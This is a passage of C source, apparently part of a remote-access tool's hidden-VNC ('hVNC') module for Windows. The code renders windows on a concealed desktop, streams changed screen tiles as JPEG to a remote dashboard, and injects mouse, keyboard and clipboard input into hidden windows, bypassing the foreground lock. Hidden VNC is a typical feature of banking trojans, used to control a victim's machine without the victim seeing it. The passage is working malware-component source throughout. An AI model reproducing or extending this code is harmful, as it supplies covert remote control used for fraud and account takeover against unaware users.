        if (win_count != grid->prev_win_count) need_full = 1;
        if ((now - grid->last_full_capture_tick) > 10000) need_full = 1;
        if (!need_full) {
            int check = (win_count < grid->prev_win_count) ? win_count : grid->prev_win_count;
            for (int i = 0; i < check; i++) {
                if (win_stack[i] != grid->prev_win_stack[i]) { need_full = 1; break; }
            }
        }
        /* Position-aware: detect window moves/resizes */
        if (!need_full) {
            int check = (win_count < 32) ? win_count : 32;
            for (int i = 0; i < check; i++) {
                RECT wr; GetWindowRect(win_stack[i], &wr);
                if (memcmp(&wr, &grid->prev_win_rects[i], sizeof(RECT)) != 0) {
                    need_full = 1; break;
                }
            }
        }

        if (need_full) {
            /* Full composite: clear background + cached PrintWindow per window */
            HBRUSH bg = CreateSolidBrush(GetSysColor(COLOR_DESKTOP));
            RECT fill_rc = {0, 0, width, height};
            FillRect(grid->persist_hdc, &fill_rc, bg);
            DeleteObject(bg);

            win_cache_cleanup(grid);

            /* Paint bottom-to-top so topmost windows occlude */
            for (int wi = win_count - 1; wi >= 0; wi--) {
                HWND hw = win_stack[wi];
                RECT wr; GetWindowRect(hw, &wr);
                int ww = wr.right - wr.left, wh = wr.bottom - wr.top;

                int ci = win_cache_find(grid, hw);
                BOOL recapture = FALSE;
                if (ci < 0) recapture = TRUE;
                else if (grid->win_cache[ci].w != ww || grid->win_cache[ci].h != wh) recapture = TRUE;
                else if (grid->win_cache[ci].needs_recapture) recapture = TRUE;
                else {
                    /* Adaptive backoff: 250ms→500ms→1s→2s→4s→8s→16s→30s based on content stability */
                    DWORD interval = 250;
                    for (int s = 0; s < grid->win_cache[ci].stable_count && interval < 30000; s++)
                        interval *= 2;
                    if (interval > 30000) interval = 30000;
                    if ((now - grid->win_cache[ci].capture_tick) >= interval) recapture = TRUE;
                }

                if (recapture) {
                    ci = win_cache_alloc(grid, hw, ww, wh);
                    if (ci < 0) {
                        /* Fallback: direct PrintWindow if cache alloc failed */
                        hvnc_print_window(hw, grid->persist_hdc);
                        continue;
                    }
                    win_cache_capture(grid, ci, hw);
                }

                /* BitBlt from cache to composite (~0.1ms vs PrintWindow's ~10ms) */
                BitBlt(grid->persist_hdc, wr.left, wr.top, ww, wh,
                       grid->win_cache[ci].hdc, 0, 0, SRCCOPY);
            }

            grid->last_full_capture_tick = now;

            /* Save window stack + positions for next comparison */
            memcpy(grid->prev_win_stack, win_stack, sizeof(HWND) * win_count);
            grid->prev_win_count = win_count;
            {
                int save = (win_count < 32) ? win_count : 32;
                for (int i = 0; i < save; i++)
                    GetWindowRect(win_stack[i], &grid->prev_win_rects[i]);
            }
        } else {
            /* Selective: only recapture the last target window via cache */
            HWND target = vnc->last_target_window;
            if (target && IsWindow(target)) {
                HWND target_top = GetAncestor(target, GA_ROOT);
                if (!target_top) target_top = target;
                int ci = win_cache_find(grid, target_top);
                if (ci >= 0) {
                    RECT wr; GetWindowRect(target_top, &wr);
                    int ww = wr.right - wr.left, wh = wr.bottom - wr.top;
                    /* Re-alloc if size changed */
                    if (grid->win_cache[ci].w != ww || grid->win_cache[ci].h != wh)
                        ci = win_cache_alloc(grid, target_top, ww, wh);
                    if (ci >= 0) {
                        win_cache_capture(grid, ci, target_top);
                        BitBlt(grid->persist_hdc, wr.left, wr.top,
                               grid->win_cache[ci].w, grid->win_cache[ci].h,
                               grid->win_cache[ci].hdc, 0, 0, SRCCOPY);
                    }
                } else {
                    /* Fallback: direct PrintWindow if not cached */
                    for (int wi = 0; wi < win_count; wi++) {
                        if (win_stack[wi] == target_top) {
                            hvnc_print_window(win_stack[wi], grid->persist_hdc);
                            break;
                        }
                    }
                }
            }
        }

        /* Point tile encoder at the persistent BGRA DIB (zero-copy) */
        grid->bgra_ptr = grid->persist_dib_bits;
        grid->bgra_pitch = grid->persist_dib_pitch;
    } else {
        /* ── Regular VNC: persistent BGRA DIB + BitBlt (zero-copy) ── */
        /* Use the same persistent DIB as hVNC — avoids per-frame
           malloc, CreateCompatibleBitmap, GetDIBits, and BGR→RGB. */
        tile_grid_ensure_dib(grid, width, height);
        if (!grid->persist_hdc || !grid->persist_dib_bits) return -1;

        HDC hdc_screen = GetDC(NULL);
        if (!hdc_screen) return -1;

        if (!BitBlt(grid->persist_hdc, 0, 0, width, height, hdc_screen, 0, 0, SRCCOPY)) {
            ReleaseDC(NULL, hdc_screen);
            return -1;
        }
        ReleaseDC(NULL, hdc_screen);

        /* Point tile encoder at persistent BGRA DIB (zero-copy, same as hVNC) */
        grid->bgra_ptr = grid->persist_dib_bits;
        grid->bgra_pitch = grid->persist_dib_pitch;
    }

    /* If resolution changed, force full redraw by clearing prev state */
    if (grid->width != width || grid->height != height) {
        memset(grid->prev, 0, sizeof(grid->prev));
        VNC_LOG("[tile] Resolution changed %dx%d -> %dx%d\n",
                grid->width, grid->height, width, height);
    }

    grid->width = width;
    grid->height = height;
    grid->stride = width * 3;
    int ts = grid->tile_size > 0 ? grid->tile_size : TILE_SIZE;
    grid->cols = (width + ts - 1) / ts;
    grid->rows = (height + ts - 1) / ts;
    if (grid->cols > MAX_TILE_COLS) grid->cols = MAX_TILE_COLS;
    if (grid->rows > MAX_TILE_ROWS) grid->rows = MAX_TILE_ROWS;

    if (!grid->tile_tmp) {
        grid->tile_tmp = (uint8_t *)malloc(ts * ts * 3);
        if (!grid->tile_tmp) return -1;
    }

    return 0;
}

/* ── Tiled frame encoder ─────────────────────────────────────────── */

/* Builds tiled payload into 'out':
 *   [1:frame_type=0x01][2:w][2:h][1:cols][1:rows]
 *   [2:cursor_x][2:cursor_y][2:num_dirty]
 *   Per dirty tile: [1:col][1:row][1:codec][4:data_len][N:data]
 * Returns number of dirty tiles, or -1 on error.
 */
static int encode_frame_tiled(tile_grid_t *grid, int quality, jpeg_buffer_t *out) {
    int bgra_mode = (grid->bgra_ptr != NULL);
    if (!bgra_mode && (!grid->raw_pixels || grid->width <= 0 || grid->height <= 0))
        return -1;
    if (bgra_mode && (grid->width <= 0 || grid->height <= 0))
        return -1;

    if (!crc32_table_ready) crc32_init();

    int ts = grid->tile_size > 0 ? grid->tile_size : TILE_SIZE;

    /* Periodic keyframe: invalidate all CRC32 entries every 30s to prevent
       accumulated tile corruption from CRC32 collisions over long sessions */
    {
        DWORD now = GetTickCount();
        if (grid->last_keyframe_tick == 0) grid->last_keyframe_tick = now;
        if ((now - grid->last_keyframe_tick) > 30000) {
            memset(grid->prev, 0, sizeof(grid->prev));
            grid->last_keyframe_tick = now;
        }
    }

    /* Motion-adaptive quality: use previous frame's dirty % to adjust quality.
       >50% dirty → reduce by 30% (heavy motion)
       >30% dirty → reduce by 15% (moderate motion)
       <15% dirty → full quality (still/text) */
    {
        int target_q = quality;
        int dp = grid->prev_dirty_pct;
        if (dp > 50)      target_q = quality * 70 / 100;
        else if (dp > 30) target_q = quality * 85 / 100;
        /* else target_q = quality (full) */
        if (target_q < 10) target_q = 10;

        /* Smooth: move 1/4 toward target each frame */
        if (grid->effective_quality == 0) grid->effective_quality = quality;
        grid->effective_quality += (target_q - grid->effective_quality + 2) / 4;
        if (grid->effective_quality < 10) grid->effective_quality = 10;
        if (grid->effective_quality > quality) grid->effective_quality = quality;
        quality = grid->effective_quality;
    }

    /* Reset output */
    out->len = 0;
    if (!out->data) {
        out->cap = 64 * 1024;
        out->data = (uint8_t *)malloc(out->cap);
        if (!out->data) return -1;
    }

    if (!grid->tile_tmp) {
        grid->tile_tmp = (uint8_t *)malloc(ts * ts * 3);
        if (!grid->tile_tmp) return -1;
    }

    /* Helper macro to grow output buffer */
    #define TILED_ENSURE(need) do { \
        if (out->len + (size_t)(need) > out->cap) { \
            size_t new_cap = (out->cap + (size_t)(need)) * 2; \
            uint8_t *nb = (uint8_t *)realloc(out->data, new_cap); \
            if (!nb) return -1; \
            out->data = nb; out->cap = new_cap; \
        } \
    } while(0)

    /* Pass 1: compute CRC32 per tile, detect solid tiles.
     * When DXGI dirty mask is available, skip CRC32 for clean tiles
     * (massive perf win — avoids hashing ~90% of pixels per frame). */
    for (int tr = 0; tr < grid->rows; tr++) {
        for (int tc = 0; tc < grid->cols; tc++) {
            int idx = tr * grid->cols + tc;

            /* DXGI optimization: skip entirely for tiles DXGI says are clean */
            if (grid->use_dxgi_dirty && !grid->dxgi_dirty[idx]) {
                /* Tile unchanged — copy prev hash so Pass 2 skips it */
                grid->current[idx].hash = grid->prev[idx].hash;
                continue;
            }

            int tile_x = tc * ts;
            int tile_y = tr * ts;
            int tile_w = (tile_x + ts <= grid->width)  ? ts : (grid->width  - tile_x);
            int tile_h = (tile_y + ts <= grid->height) ? ts : (grid->height - tile_y);

            /* CRC32 across all pixel rows of this tile */
            uint32_t hash = 0xFFFFFFFFu;
            uint8_t r0, g0, b0;

            if (bgra_mode) {
                /* BGRA path: hash from mapped BGRA buffer (4 bytes/pixel) */
                for (int y = 0; y < tile_h; y++) {
                    const uint8_t *row = grid->bgra_ptr + (tile_y + y) * grid->bgra_pitch + tile_x * 4;
                    int row_bytes = tile_w * 4;
                    for (int b = 0; b < row_bytes; b++)
                        hash = crc32_table[(hash ^ row[b]) & 0xFF] ^ (hash >> 8);
                }
                const uint8_t *p0 = grid->bgra_ptr + tile_y * grid->bgra_pitch + tile_x * 4;
                r0 = p0[2]; g0 = p0[1]; b0 = p0[0]; /* BGRA → RGB */
            } else {
                /* RGB path: hash from raw_pixels buffer (3 bytes/pixel) */
                for (int y = 0; y < tile_h; y++) {
                    const uint8_t *row = grid->raw_pixels + (tile_y + y) * grid->stride + tile_x * 3;
                    int row_bytes = tile_w * 3;
                    for (int b = 0; b < row_bytes; b++)
                        hash = crc32_table[(hash ^ row[b]) & 0xFF] ^ (hash >> 8);
                }
                const uint8_t *p0 = grid->raw_pixels + tile_y * grid->stride + tile_x * 3;
                r0 = p0[0]; g0 = p0[1]; b0 = p0[2];
            }
            hash ^= 0xFFFFFFFFu;
            grid->current[idx].hash = hash;

            /* Solid color detection: sample corners + center, then verify */
            int is_solid = 1;
            int sx[] = {0, tile_w - 1, 0, tile_w - 1, tile_w / 2};
            int sy[] = {0, 0, tile_h - 1, tile_h - 1, tile_h / 2};
            for (int s = 0; s < 5 && is_solid; s++) {
                uint8_t sr, sg, sb;
                if (bgra_mode) {
                    const uint8_t *ps = grid->bgra_ptr + (tile_y + sy[s]) * grid->bgra_pitch + (tile_x + sx[s]) * 4;
                    sr = ps[2]; sg = ps[1]; sb = ps[0];
                } else {
                    const uint8_t *ps = grid->raw_pixels + (tile_y + sy[s]) * grid->stride + (tile_x + sx[s]) * 3;
                    sr = ps[0]; sg = ps[1]; sb = ps[2];
                }
                if (sr != r0 || sg != g0 || sb != b0)
                    is_solid = 0;
            }

            if (is_solid) {
                for (int y = 0; y < tile_h && is_solid; y++) {
                    if (bgra_mode) {
                        const uint8_t *row = grid->bgra_ptr + (tile_y + y) * grid->bgra_pitch + tile_x * 4;
                        for (int x = 0; x < tile_w && is_solid; x++) {
                            if (row[x*4+2] != r0 || row[x*4+1] != g0 || row[x*4] != b0)
                                is_solid = 0;
                        }
                    } else {
                        const uint8_t *row = grid->raw_pixels + (tile_y + y) * grid->stride + tile_x * 3;
                        for (int x = 0; x < tile_w && is_solid; x++) {
                            if (row[x*3] != r0 || row[x*3+1] != g0 || row[x*3+2] != b0)
                                is_solid = 0;
                        }
                    }
                }
            }

            grid->current[idx].is_solid = (uint8_t)is_solid;
            grid->current[idx].r = r0;
            grid->current[idx].g = g0;
            grid->current[idx].b = b0;
        }
    }

    /* Build tiled payload header (13 bytes) */
    TILED_ENSURE(13);

    out->data[out->len++] = FRAME_TYPE_TILED;
    /* screen_w (u16 LE) */
    out->data[out->len++] = (uint8_t)(grid->width);
    out->data[out->len++] = (uint8_t)(grid->width >> 8);
    /* screen_h (u16 LE) */
    out->data[out->len++] = (uint8_t)(grid->height);
    out->data[out->len++] = (uint8_t)(grid->height >> 8);
    /* tile_cols, tile_rows */
    out->data[out->len++] = (uint8_t)grid->cols;
    out->data[out->len++] = (uint8_t)grid->rows;
    /* cursor position */
    POINT cursor_pos = {0, 0};
    GetCursorPos(&cursor_pos);
    uint16_t cx = (uint16_t)((cursor_pos.x >= 0 && cursor_pos.x < grid->width) ? cursor_pos.x : 0);
    uint16_t cy = (uint16_t)((cursor_pos.y >= 0 && cursor_pos.y < grid->height) ? cursor_pos.y : 0);
    out->data[out->len++] = (uint8_t)(cx);
    out->data[out->len++] = (uint8_t)(cx >> 8);
    out->data[out->len++] = (uint8_t)(cy);
    out->data[out->len++] = (uint8_t)(cy >> 8);
    /* num_dirty placeholder */
    size_t num_dirty_offset = out->len;
    out->data[out->len++] = 0;
    out->data[out->len++] = 0;

    /* Pass 2: encode dirty tiles */
    int actual_dirty = 0;
    /* Use persistent tile JPEG buffer from grid (reused across frames) */
    jpeg_buffer_t *tile_jpeg = &grid->tile_jpeg;

    for (int tr = 0; tr < grid->rows; tr++) {
        for (int tc = 0; tc < grid->cols; tc++) {
            int idx = tr * grid->cols + tc;
            if (grid->current[idx].hash == grid->prev[idx].hash)
                continue; /* clean — skip */

            int tile_x = tc * ts;
            int tile_y = tr * ts;
            int tile_w = (tile_x + ts <= grid->width)  ? ts : (grid->width  - tile_x);
            int tile_h = (tile_y + ts <= grid->height) ? ts : (grid->height - tile_y);

            if (grid->current[idx].is_solid) {
                /* RLE_SOLID: col, row, codec, data_len=3, R, G, B */
                TILED_ENSURE(10);
                out->data[out->len++] = (uint8_t)tc;
                out->data[out->len++] = (uint8_t)tr;
                out->data[out->len++] = TILE_CODEC_RLE_SOLID;
                out->data[out->len++] = 3; out->data[out->len++] = 0;
                out->data[out->len++] = 0; out->data[out->len++] = 0;
                out->data[out->len++] = grid->current[idx].r;
                out->data[out->len++] = grid->current[idx].g;
                out->data[out->len++] = grid->current[idx].b;
                actual_dirty++;
            } else {
                /* Adaptive quality: low-variance tiles (text/UI) get boosted quality,
                 * but never exceed the user's quality slider (upper bound).
                 * Sample directly from source buffer (no tile_tmp copy needed for BGRA). */
                int tile_quality = quality;
                {
                    uint32_t sampled[16];
                    int unique = 0, si = 0;
                    int step_x = tile_w > 4 ? tile_w / 4 : 1;
                    int step_y = tile_h > 4 ? tile_h / 4 : 1;
                    for (int sy = 0; sy < tile_h && si < 16; sy += step_y) {
                        for (int ssx = 0; ssx < tile_w && si < 16; ssx += step_x) {
                            uint8_t sr, sg, sb;
                            if (bgra_mode) {
                                const uint8_t *p = grid->bgra_ptr + (tile_y + sy) * grid->bgra_pitch + (tile_x + ssx) * 4;
                                sr = p[2]; sg = p[1]; sb = p[0]; /* BGRA → RGB */
                            } else {
                                const uint8_t *p = grid->raw_pixels + (tile_y + sy) * grid->stride + (tile_x + ssx) * 3;
                                sr = p[0]; sg = p[1]; sb = p[2];
                            }
                            sampled[si++] = ((uint32_t)sr << 16) | ((uint32_t)sg << 8) | sb;
                        }
                    }
                    unique = 1;
                    for (int i = 1; i < si; i++) {
                        int found = 0;
                        for (int j = 0; j < i; j++) {
                            if (sampled[i] == sampled[j]) { found = 1; break; }
                        }
                        if (!found) unique++;
                    }
                    /* Respect user slider as upper bound: min(adaptive, user) */
                    if (unique <= 4) {
                        int adaptive = 95;
                        tile_quality = adaptive < quality ? adaptive : quality;
                    }
                }

                /* JPEG-encode this tile via TurboJPEG (SIMD-accelerated) */
                if (bgra_mode) {
                    /* Zero-copy BGRA path: point directly at tile's top-left pixel
                       in the persistent BGRA DIB. tjCompress2 reads tile_h rows at
                       bgra_pitch-byte intervals — correctly reads just the tile. */
                    const uint8_t *src = grid->bgra_ptr + tile_y * grid->bgra_pitch + tile_x * 4;

                    /* Ensure buffer capacity */
                    unsigned long maxSize = tjBufSize(tile_w, tile_h, TJSAMP_420);
                    if (tile_jpeg->cap < maxSize) {
                        uint8_t *nb = (uint8_t *)realloc(tile_jpeg->data, maxSize);
                        if (!nb) continue;
                        tile_jpeg->data = nb;
                        tile_jpeg->cap = maxSize;
                    }

                    unsigned long jpegSize = (unsigned long)tile_jpeg->cap;
                    unsigned char *jpegBuf = tile_jpeg->data;
                    int rc = tjCompress2(grid->tj_compressor, src,
                        tile_w, grid->bgra_pitch,  /* width, pitch (full-image stride) */
                        tile_h, TJPF_BGRA,         /* encode from BGRA directly */
                        &jpegBuf, &jpegSize,
                        TJSAMP_420, tile_quality,
                        TJFLAG_FASTDCT | TJFLAG_NOREALLOC);
                    if (rc != 0) continue;  /* skip on encode failure */
                    tile_jpeg->data = jpegBuf;
                    tile_jpeg->len = (size_t)jpegSize;
                } else {
                    /* RGB fallback path: copy tile into contiguous tile_tmp, then encode */
                    for (int y = 0; y < tile_h; y++) {
                        const uint8_t *src = grid->raw_pixels + (tile_y + y) * grid->stride + tile_x * 3;
                        memcpy(grid->tile_tmp + y * tile_w * 3, src, tile_w * 3);
                    }

                    unsigned long maxSize = tjBufSize(tile_w, tile_h, TJSAMP_420);
                    if (tile_jpeg->cap < maxSize) {
                        uint8_t *nb = (uint8_t *)realloc(tile_jpeg->data, maxSize);
                        if (!nb) continue;
                        tile_jpeg->data = nb;
                        tile_jpeg->cap = maxSize;
                    }

                    unsigned long jpegSize = (unsigned long)tile_jpeg->cap;
                    unsigned char *jpegBuf = tile_jpeg->data;
                    int rc = tjCompress2(grid->tj_compressor, grid->tile_tmp,
                        tile_w, 0,  /* width, pitch=0 means tight (width * pixelSize) */
                        tile_h, TJPF_RGB,
                        &jpegBuf, &jpegSize,
                        TJSAMP_420, tile_quality,
                        TJFLAG_FASTDCT | TJFLAG_NOREALLOC);
                    if (rc != 0) continue;
                    tile_jpeg->data = jpegBuf;
                    tile_jpeg->len = (size_t)jpegSize;
                }

                TILED_ENSURE(7 + tile_jpeg->len);
                out->data[out->len++] = (uint8_t)tc;
                out->data[out->len++] = (uint8_t)tr;
                out->data[out->len++] = TILE_CODEC_JPEG;
                uint32_t jlen = (uint32_t)tile_jpeg->len;
                out->data[out->len++] = (uint8_t)(jlen);
                out->data[out->len++] = (uint8_t)(jlen >> 8);
                out->data[out->len++] = (uint8_t)(jlen >> 16);
                out->data[out->len++] = (uint8_t)(jlen >> 24);
                memcpy(out->data + out->len, tile_jpeg->data, tile_jpeg->len);
                out->len += tile_jpeg->len;
                actual_dirty++;
            }
        }
    }

    /* Fill in actual dirty count */
    out->data[num_dirty_offset]     = (uint8_t)(actual_dirty);
    out->data[num_dirty_offset + 1] = (uint8_t)(actual_dirty >> 8);

    /* tile_jpeg is persistent in grid — not freed here */

    /* Swap current → prev */
    memcpy(grid->prev, grid->current, sizeof(tile_state_t) * MAX_TILES);

    /* Track dirty percentage for motion-adaptive quality + adaptive tile sizing */
    {
        int total = grid->cols * grid->rows;
        int pct = total > 0 ? (actual_dirty * 100 / total) : 0;
        grid->prev_dirty_pct = pct;
        /* Record in ring buffer for adaptive tile sizing */
        grid->dirty_history[grid->dirty_history_idx % DIRTY_HISTORY_LEN] = pct;
        grid->dirty_history_idx++;
        if (grid->dirty_history_count < DIRTY_HISTORY_LEN) grid->dirty_history_count++;
    }

    #undef TILED_ENSURE

    /* Log stats periodically */
    {
        static int tiled_log_counter = 0;
        if ((tiled_log_counter % 150) == 0) {
            int total = grid->cols * grid->rows;
            VNC_LOG("[tile] frame: %d/%d dirty (%d%% saved, eff_q=%d), payload %zu bytes\n",
                    actual_dirty, total,
                    total > 0 ? ((total - actual_dirty) * 100 / total) : 0,
                    grid->effective_quality,
                    out->len);
        }
        tiled_log_counter++;
    }

    return actual_dirty;
}

/* ── hVNC input via PostMessage ────────────────────────────────────── */

/* Find the deepest child window at the given screen point.
   WindowFromPoint only returns top-level windows; this drills down
   to the actual child that should receive input (e.g., SysListView32
   inside Progman's SHELLDLL_DefView).
   Note: CWP_SKIPTRANSPARENT is NOT used because Windows 11 shell
   controls (DirectUIHWND, ShellTabWindowClass) use WS_EX_TRANSPARENT
   and would be skipped. */
static HWND hvnc_deep_window_from_point(POINT screen_pt) {
    HWND hwnd = WindowFromPoint(screen_pt);
    if (!hwnd) return NULL;

    /* Drill into child windows */
    POINT client_pt = screen_pt;
    ScreenToClient(hwnd, &client_pt);
    for (int depth = 0; depth < 10; depth++) {
        HWND child = ChildWindowFromPointEx(hwnd, client_pt,
                                             CWP_SKIPINVISIBLE);
        if (!child || child == hwnd) break;
        /* Convert coordinates to child's client space */
        MapWindowPoints(hwnd, child, &client_pt, 1);
        hwnd = child;
    }
    return hwnd;
}

/* Bring a top-level window to the foreground on the hidden desktop.
   This ensures the window receives keyboard focus for subsequent
   key events.  Uses AttachThreadInput to bypass foreground lock. */
static void hvnc_activate_window(HWND hwnd) {
    HWND top = GetAncestor(hwnd, GA_ROOT);
    if (!top) top = hwnd;
    DWORD cur_tid = GetCurrentThreadId();
    DWORD wnd_tid = GetWindowThreadProcessId(top, NULL);
    if (cur_tid != wnd_tid) {
        AttachThreadInput(cur_tid, wnd_tid, TRUE);
    }
    SetForegroundWindow(top);
    SetFocus(hwnd);
    if (cur_tid != wnd_tid) {
        AttachThreadInput(cur_tid, wnd_tid, FALSE);
    }
}

static void hvnc_process_input_events(vnc_state_t *vnc, tile_grid_t *grid, const uint8_t *data, size_t len) {
    if (len < 4) return;

    uint32_t num_events = data[0] | ((uint32_t)data[1] << 8) |
                          ((uint32_t)data[2] << 16) | ((uint32_t)data[3] << 24);
    size_t offset = 4;

    /* Called from the capture thread which is on the hidden desktop */

    if (num_events > 0) {
        vnc->last_input_tick = GetTickCount();
        static int input_log_counter = 0;
        if (input_log_counter < 20 || (input_log_counter % 100) == 0) {
            VNC_LOG("[hVNC-input] %u events in %zu bytes\n", num_events, len);
        }
        input_log_counter++;
    }

    for (uint32_t i = 0; i < num_events && offset < len; i++) {
        uint8_t event_type = data[offset++];

        switch (event_type) {
        case 0x01: { /* mouse_move */
            if (offset + 4 > len) return;
            uint16_t x = data[offset] | ((uint16_t)data[offset + 1] << 8);
            uint16_t y = data[offset + 2] | ((uint16_t)data[offset + 3] << 8);
            offset += 4;

            POINT pt = { (LONG)x, (LONG)y };
            HWND hwnd = hvnc_deep_window_from_point(pt);
            if (hwnd) {
                ScreenToClient(hwnd, &pt);
                PostMessageW(hwnd, WM_MOUSEMOVE, 0, MAKELPARAM(pt.x, pt.y));
                /* Reset cursor after mouse move to suppress spinning circle */
                hvnc_reset_cursor();
            }
            break;
        }
        case 0x02: { /* mouse_button */
            if (offset + 6 > len) return;
            uint8_t button = data[offset];
            uint8_t action = data[offset + 1];
            uint16_t x = data[offset + 2] | ((uint16_t)data[offset + 3] << 8);
            uint16_t y = data[offset + 4] | ((uint16_t)data[offset + 5] << 8);
            offset += 6;

            POINT pt = { (LONG)x, (LONG)y };
            HWND hwnd = hvnc_deep_window_from_point(pt);
            if (hwnd) {
                /* Diagnostic logging for first 20 clicks */
                {
                    static int click_log_count = 0;
                    if (click_log_count < 20) {
                        char cls[64] = {0};
                        GetClassNameA(hwnd, cls, sizeof(cls));
                        RECT wr;
                        GetWindowRect(hwnd, &wr);
                        POINT cpt = pt;
                        ScreenToClient(hwnd, &cpt);
                        VNC_LOG("[hVNC-input] click btn=%u act=%u screen=(%u,%u) -> hwnd=%p class='%s' "
                                "winrect=(%ld,%ld,%ld,%ld) client=(%ld,%ld)\n",
                                button, action, x, y, (void *)hwnd, cls,
                                wr.left, wr.top, wr.right, wr.bottom,
                                cpt.x, cpt.y);
                        click_log_count++;
                    }
                }
                ScreenToClient(hwnd, &pt);
                LPARAM lp = MAKELPARAM(pt.x, pt.y);
                UINT msg_down, msg_up;
                WPARAM wp = 0;

                if (button == 0) { /* left */
                    msg_down = WM_LBUTTONDOWN; msg_up = WM_LBUTTONUP; wp = MK_LBUTTON;
                } else if (button == 1) { /* middle */
                    msg_down = WM_MBUTTONDOWN; msg_up = WM_MBUTTONUP; wp = MK_MBUTTON;
                } else { /* right */
                    msg_down = WM_RBUTTONDOWN; msg_up = WM_RBUTTONUP; wp = MK_RBUTTON;
                }

                /* Activate the window so it receives focus/keyboard */
                if (action == 1) {
                    hvnc_activate_window(hwnd);
                }

                BOOL posted = PostMessageW(hwnd, action == 1 ? msg_down : msg_up, action == 1 ? wp : 0, lp);
                if (!posted) {
                    VNC_LOG("[hVNC-input] PostMessage failed: %lu\n", GetLastError());
                }

                /* Reset cursor to arrow — suppresses "app starting" spinning circle.
                   Also send WM_SETCURSOR to the target window to clear its cursor state. */
                hvnc_reset_cursor();
                PostMessageW(hwnd, WM_SETCURSOR, (WPARAM)hwnd,
                             MAKELPARAM(HTCLIENT, WM_LBUTTONDOWN));

                /* Track last clicked window for keyboard routing +
                   mark window cache dirty so next frame recaptures it */
                if (action == 1) {
                    vnc->last_target_window = hwnd;
                    if (grid) {
                        HWND top = GetAncestor(hwnd, GA_ROOT);
                        if (!top) top = hwnd;
                        int ci = win_cache_find(grid, top);
                        if (ci >= 0) grid->win_cache[ci].needs_recapture = TRUE;
                    }
                }
            }
            break;
        }
        case 0x03: { /* mouse_scroll */
            if (offset + 6 > len) return;
            int16_t delta = (int16_t)(data[offset] | ((uint16_t)data[offset + 1] << 8));
            uint16_t x = data[offset + 2] | ((uint16_t)data[offset + 3] << 8);
            uint16_t y = data[offset + 4] | ((uint16_t)data[offset + 5] << 8);
            offset += 6;

            POINT pt = { (LONG)x, (LONG)y };
            HWND hwnd = hvnc_deep_window_from_point(pt);
            if (hwnd) {
                /* WM_MOUSEWHEEL uses screen coordinates in lParam */
                PostMessageW(hwnd, WM_MOUSEWHEEL,
                             MAKEWPARAM(0, delta),
                             MAKELPARAM(pt.x, pt.y));
                /* Scrolling changes visible content — mark window dirty */
                if (grid) {
                    HWND top = GetAncestor(hwnd, GA_ROOT);
                    if (!top) top = hwnd;
                    int ci = win_cache_find(grid, top);
                    if (ci >= 0) grid->win_cache[ci].needs_recapture = TRUE;
                }
            }
            break;
        }
        case 0x04: { /* key */
            if (offset + 7 > len) return;
            uint8_t action = data[offset];
            uint16_t vk = data[offset + 1] | ((uint16_t)data[offset + 2] << 8);
            uint32_t scan = data[offset + 3] | ((uint32_t)data[offset + 4] << 8) |
                           ((uint32_t)data[offset + 5] << 16) | ((uint32_t)data[offset + 6] << 24);
            offset += 7;

            HWND target = vnc->last_target_window;
            if (target && IsWindow(target)) {
                /* Virtual keyboard state for ToUnicode character generation */
                static BYTE kb_state[256] = {0};

                /* Get real scan code if dashboard sent 0 */
                if (scan == 0) {
                    scan = MapVirtualKeyW((UINT)vk, MAPVK_VK_TO_VSC);
                }

                /* Update modifier state (must happen before ToUnicode) */
                if (action == 1) {
                    if (vk == VK_SHIFT || vk == VK_LSHIFT || vk == VK_RSHIFT)
                        kb_state[VK_SHIFT] = 0x80;
                    if (vk == VK_CONTROL || vk == VK_LCONTROL || vk == VK_RCONTROL)
                        kb_state[VK_CONTROL] = 0x80;
                    if (vk == VK_MENU || vk == VK_LMENU || vk == VK_RMENU)
                        kb_state[VK_MENU] = 0x80;
                    if (vk == VK_CAPITAL)
                        kb_state[VK_CAPITAL] ^= 0x01;
                } else {
                    if (vk == VK_SHIFT || vk == VK_LSHIFT || vk == VK_RSHIFT)
                        kb_state[VK_SHIFT] = 0;
                    if (vk == VK_CONTROL || vk == VK_LCONTROL || vk == VK_RCONTROL)
                        kb_state[VK_CONTROL] = 0;
                    if (vk == VK_MENU || vk == VK_LMENU || vk == VK_RMENU)
                        kb_state[VK_MENU] = 0;
                }

                /* Extended key detection via MapVirtualKeyW */
                int is_extended = 0;
                {
                    UINT vsc_ex = MapVirtualKeyW((UINT)vk, MAPVK_VK_TO_VSC_EX);
                    if (vsc_ex & 0xE000) is_extended = 1;
                }
                /* Also explicitly flag known extended keys */
                if (vk == VK_RCONTROL || vk == VK_RMENU ||
                    vk == VK_LWIN || vk == VK_RWIN || vk == VK_APPS ||
                    vk == VK_NUMLOCK || vk == VK_SNAPSHOT || vk == VK_DIVIDE ||
                    (vk >= VK_PRIOR && vk <= VK_DELETE))
                    is_extended = 1;

                /* Build lParam: repeat=1, scancode, extended flag, transition */
                LPARAM lp = 1;
                lp |= ((LPARAM)(scan & 0xFF)) << 16;
                if (is_extended) lp |= (1 << 24);
                if (action == 0) lp |= (1 << 31) | (1 << 30);

                PostMessageW(target, action == 1 ? WM_KEYDOWN : WM_KEYUP, (WPARAM)vk, lp);

                /* Mark target window cache dirty on keypress */
                if (grid && action == 1) {
                    HWND top = GetAncestor(target, GA_ROOT);
                    if (!top) top = target;
                    int wci = win_cache_find(grid, top);
                    if (wci >= 0) grid->win_cache[wci].needs_recapture = TRUE;
                }

                /* WM_CHAR generation via ToUnicode (critical for text input) */
                if (action == 1) {
                    WCHAR chars[4] = {0};
                    int rc = ToUnicode((UINT)vk, (UINT)scan, kb_state,
                                       chars, 4, 0);
                    if (rc > 0) {
                        /* Printable character(s) produced */
                        LPARAM char_lp = lp & ~((LPARAM)1 << 31); /* clear transition bit */
                        for (int ci = 0; ci < rc; ci++)
                            PostMessageW(target, WM_CHAR, (WPARAM)chars[ci], char_lp);
                    } else if (rc < 0) {
                        /* Dead key: call ToUnicode again to clear internal state */
                        ToUnicode((UINT)vk, (UINT)scan, kb_state, chars, 4, 0);
                    }
                }
            }
            break;
        }
        case 0x05: { /* clipboard — same as regular VNC */
            if (offset + 4 > len) return;
            uint32_t text_len = data[offset] | ((uint32_t)data[offset + 1] << 8) |
                               ((uint32_t)data[offset + 2] << 16) | ((uint32_t)data[offset + 3] << 24);
            offset += 4;
            if (offset + text_len > len) return;

            if (OpenClipboard(NULL)) {
                EmptyClipboard();
                HGLOBAL hMem = GlobalAlloc(GMEM_MOVEABLE, text_len + 1);
                if (hMem) {
                    char *pMem = (char *)GlobalLock(hMem);
                    if (pMem) {
                        memcpy(pMem, data + offset, text_len);
                        pMem[text_len] = '\0';
                        GlobalUnlock(hMem);
